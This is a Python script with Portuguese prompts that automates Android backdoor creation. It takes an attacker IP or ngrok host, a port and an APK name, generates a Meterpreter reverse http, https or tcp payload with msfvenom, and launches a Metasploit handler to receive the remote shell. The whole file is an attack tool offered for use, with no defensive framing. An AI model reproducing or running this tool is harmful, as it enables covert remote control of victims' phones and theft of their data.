
#!/usr/bin/env python
# -*- coding: utf-8 -*-

# Bibliotecas
from os import system


def apkinjection():
    while True:
        system("clear")
        print(
        """
                    _           _     _   _    _            _    _            
    /\             | |         (_)   | | | |  | |          | |  (_)            
   /  \   _ __   __| |_ __ ___  _  __| | | |__| | __ _  ___| | ___ _ __   __ _ 
  / /\ \ | '_ \ / _` | '__/ _ \| |/ _` | |  __  |/ _` |/ __| |/ / | '_ \ / _` |
 / ____ \| | | | (_| | | | (_) | | (_| | | |  | | (_| | (__|   <| | | | | (_| |
/_/    \_\_| |_|\__,_|_|  \___/|_|\__,_| |_|  |_|\__,_|\___|_|\_\_|_| |_|\__, |
                                                selage __/ |
                                                                         |___/ """)

        host = str(input("[❗️] - IP/NGROK: "))
        port = int(input("[❗️] - Port: "))
        name = str(input("[❗️] - Name app (Example: backdoor.apk): "))
    
        # Paylaod
        print("""
📍️ ANDROID BACKDOOR 📱️👾️

[01] - android/meterpreter/reverse_http
[02] - android/meterpreter/reverse_https
[03] - android/meterpreter/reverse_tcp
		""")
        cmd = str(input("➡️  "))

        if cmd == "1":
            system("clear")
            print("📍️ Criando Backdoor com reverse http")
            system(
                f"msfvenom -p android/meterpreter/reverse_http LHOST={host} LPORT={port} R > {name}"
            )
            print("Backdoor criada com sucesso! ✅️")
            system("clear")
            print("\nIniciando o ouvinte Metasploit e um Bom Hacking")
            system("service postgresql start")
            system(
                    f'msfconsole -qx "use exploit/multi/handler; set PAYLOAD android/meterpreter/reverse_http; set LHOST {host}; set LPORT {port}; run"'
                )

        elif cmd == "2":
            system("clear")
            print("📍️ Criando Backdoor com reverse https")
            system(
                f"msfvenom -p android/meterpreter/reverse_https LHOST={host} LPORT={port} R > {name}"
            )
            print("Backdoor criada com sucesso! ✅️")
            system("clear")
            print("\nIniciando o ouvinte Metasploit e um Bom Hacking")
            system("service postgresql start")
            system(
                    f'msfconsole -qx "use exploit/multi/handler; set PAYLOAD android/meterpreter/reverse_https; set LHOST {host}; set LPORT {port}; run"'
                )

        elif cmd == "3":
            system("clear")
            print("📍️ Criando Backdoor com reverse tcp")
            system(
                f"msfvenom -p android/meterpreter/reverse_tcp LHOST={host} LPORT={port} R > {name}"
            )
            print("Backdoor criada com sucesso! ✅️")
            system("clear")
            print("\nIniciando o ouvinte Metasploit e um Bom Hacking")
            system("service postgresql start")
            system(
                    f'msfconsole -qx "use exploit/multi/handler; set PAYLOAD android/meterpreter/reverse_tcp; set LHOST {host}; set LPORT {port}; run"'
                )
                
        else:
            print("Comando invalido")
            back_menu = input("Voltar ao Menu Principal [y/n ] ")
            if back_menu.upper() == 'Y':
                exit()
            elif back_menu.upper() == 'N':
                exit()